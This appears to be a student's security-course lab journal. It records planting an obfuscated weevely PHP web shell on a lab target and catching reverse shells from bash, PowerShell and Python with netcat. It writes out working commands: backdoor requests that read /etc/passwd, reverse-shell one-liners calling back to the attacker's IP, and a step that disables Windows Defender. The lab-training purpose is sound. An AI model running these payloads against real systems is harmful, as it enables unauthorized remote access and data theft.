# Introduction

For this week there were two labs one used the program `weevely` which is installed on kali linux by default to allow an encrypted shell to be placed on the target so it is harder for the target to detect what the pentester is doing. The other part of this week's lab was working with different types of reverse shells. 

- [Weevely Lab](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8#weevely-lab)
  - [Using simple backdoor](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#using-the-simple-backdoor)
  - [Improving with Weevely](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#improving-with-weevely)
  - [Reflection](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#reflection)
- [Reverse Shells](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#reverse-shells)
  - [Bash reverse shell](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#bash-reverse-shell)
  - [Windows Powershell shell](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#windows-powershell-shell)
  - [Python reverse shell](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#python-reverse-shell) 
  - [Reflection](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-Week-8/#reflection-1)

# Weevely Lab 
For the weevely lab weevely is used to obfuscate a php shell on a target and run commands.

## Using the simple backdoor 
Before when a shell was deployed on a system all the commands a user ran can be easily viewed in plaintext. If a system has any type of IDS on it the activity will immediately be marked as suspicious and will stop everything the penester is trying to do. Below the `simple-backdoor.php` script was ran and printed out the contents of `/etc/passwd`
```
curl -X GET "http://10.0.5.25/upload/emily-reverse-2.php?cmd=cat+/etc/passwd"
```
![cat-etc-passwd](https://user-images.githubusercontent.com/61421800/139466688-8f2067a5-84ce-403c-a218-ced441d2dcc2.PNG)

As shown it will show the contents of /etc/passwd although in a wireshark capture the command itself and the contents of the `/etc/passwd` are seen with wireshark.

![1](https://user-images.githubusercontent.com/61421800/139467258-f31bd4ab-27d5-4d3c-9cf3-63ec4ade7b25.PNG)

![wireshark](https://user-images.githubusercontent.com/61421800/139467453-63cca5e7-03f6-4941-b075-1fda08249be0.PNG)

## Improving with Weevely 

This is not ideal so weekly can be used to obfuscate the commands used. First an agent for weevely is generated in the following command structure is used
```
weevely generate [enter a password] [enter the path for the agent to be saved in]
```
For my machine I ran the following
```
weevely generate 7582 /home/champuser/week8/emily-php.php
```
![generate-weevely-agent](https://user-images.githubusercontent.com/61421800/139453447-e01d37d1-0b6a-4b14-a769-8db09b754c9c.PNG)

As seen in the screenshot below this php script is not easily readable 

![agent-contents](https://user-images.githubusercontent.com/61421800/139453444-0d534961-1014-4608-8335-babc71014cc3.PNG)

Next the file was uploaded via the ftp server.

![place-weevely-file](https://user-images.githubusercontent.com/61421800/139453443-985ac3ff-679d-4cd9-bc01-95c31b03d27e.PNG)

Next weevely can connect to the uploaded script with the following command 

```
weevely http://10.0.5.25/upload/emily-php.php 7582
```
After commands can be run such as `whoami` or `ifconfig`

![2](https://user-images.githubusercontent.com/61421800/139453697-e9f81ecd-4845-4b03-a19d-ea6e38f7a942.PNG)

Now when viewing with wireshark it is shown when running commands such as /etc/passwd all the traffic is obfuscated so the contents of /etc/passwd are never being sent as plaintext. 

![3](https://user-images.githubusercontent.com/61421800/139454057-b96ae1dc-51a4-4f4e-b57e-6b68b77b31c9.PNG)

## Reflection

For this lab everything went fairly smoothly and weevely was very easy to use. I liked using weevely more than the simple backdoor since I could write commands with a space without having to put a `+` when using the simple backdoor. Although it is important with weevely to not loose the key. It was also nice how weevely obfuscated all the data although I wonder if a more advanced IDS could detect if a weevely shell has been added to the system.  

# Reverse Shells 
In a reverse shell a script is placed on the target machine and will force it to connect to the attacking machine. This can be helpful to avoid firewall rules since they are more lack on the outbound connections formed. 

## Bash reverse shell

For the first shell it is added to a generic Rocky Linux server. First I signed into the machine located on `10.0.17.208` with  the cyber.local credentials. Next the ip address of the kali machine was used. The ip address on the eth0 interface was used which is `10.0.17.159`. Next On the kali machine a netcat listener was setup on port `4449` ready to catch the shell. Finally the bash script was run the the Rocky Linux Server

```'
/bin/bash -i >& /dev/tcp/10.0.17.159/4449 -0>&1
```
On the kali machine the following netcat command was used to catch the bash shell
```
nc -nlv -p 4449
```

![1](https://user-images.githubusercontent.com/61421800/139457630-e329d77b-056c-4bd7-9d15-b5aaf1573488.PNG)

Once the script was executed commands can be from from the kali machine to the Rocky Linux server. In wireshark all the commands and output sent from the kali machine to the target were captured.

![1 1](https://user-images.githubusercontent.com/61421800/139457614-86325a57-e676-4779-ba12-30b8bf8da4c7.PNG)

Next a very similar bash script was uploaded to the pippen target. Below is the script was created and given read,write,and execute permissions for everyone
```
echo "/bin/bash -i >& /dev/tcp/10.0.99.106/4449 0>&1" > emily.sh
chmod 777 emily.sh
```
Next the script was uploaded with weevely 

![upload-script-with-weevely](https://user-images.githubusercontent.com/61421800/139471533-eb60ec06-ac84-44fa-b7cb-bf086f5ac1c4.PNG)

Finally the script was executed with the command 
```
curl -X GET "http://10.0.5.25/upload/emily-reverse-2.php?cmd=./emily.sh"  
```
Then this allowed the kali machine to input commands to the pippin target.

![2](https://user-images.githubusercontent.com/61421800/139461510-6cbec363-dfcb-4cd7-bf79-c0025f4791df.PNG)


## Windows Powershell shell

Next a windows shell was executed using a powershell script on the windows target machine. Below is the script

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.159',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; 
while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = 
(iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = 
([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
When the command tries to execute Windows Defender will catch this and prevent the script from running since it knows its malicious.

![windows-script-fail](https://user-images.githubusercontent.com/61421800/139462916-1f781b82-e2bc-45a1-b5ab-b284fa9cea4d.PNG)

To run the script Windows Defender needs to be disabled on the windows machine 

![turn-off-defender](https://user-images.githubusercontent.com/61421800/139463251-60428ea8-0aa5-4fe0-9404-dbf92a9e5e55.PNG)

Now when re-running the script it will function and allow the kali machine to connect to the windows machine and run commands.

![3](https://user-images.githubusercontent.com/61421800/139463499-724a4bb9-21bd-445f-afa6-731ebfbbe8e7.PNG)

## Python reverse shell
Next a python script can be run on a system to create a reverse shell.
script taken from [here](https://highon.coffee/blog/reverse-shell-cheat-sheet/) 
The python script was as follows 
```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.159",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
![4](https://user-images.githubusercontent.com/61421800/139465194-827bf9e6-a666-46cc-89ce-523d50a7d2ae.PNG)

## Reflection

For this section it was also fairly straight forward. Even finding a reverse shell on the internet from the last week I tried to get a reverse shell on pippin but I didn't know what I was doing exactly so it didn't work, but as I went through this lab I knew more of what I needed to do. Plus I already knew where to look for possible scripts for a reverse script. Also windows was not very difficult as it was easy to turn off windows defender.    
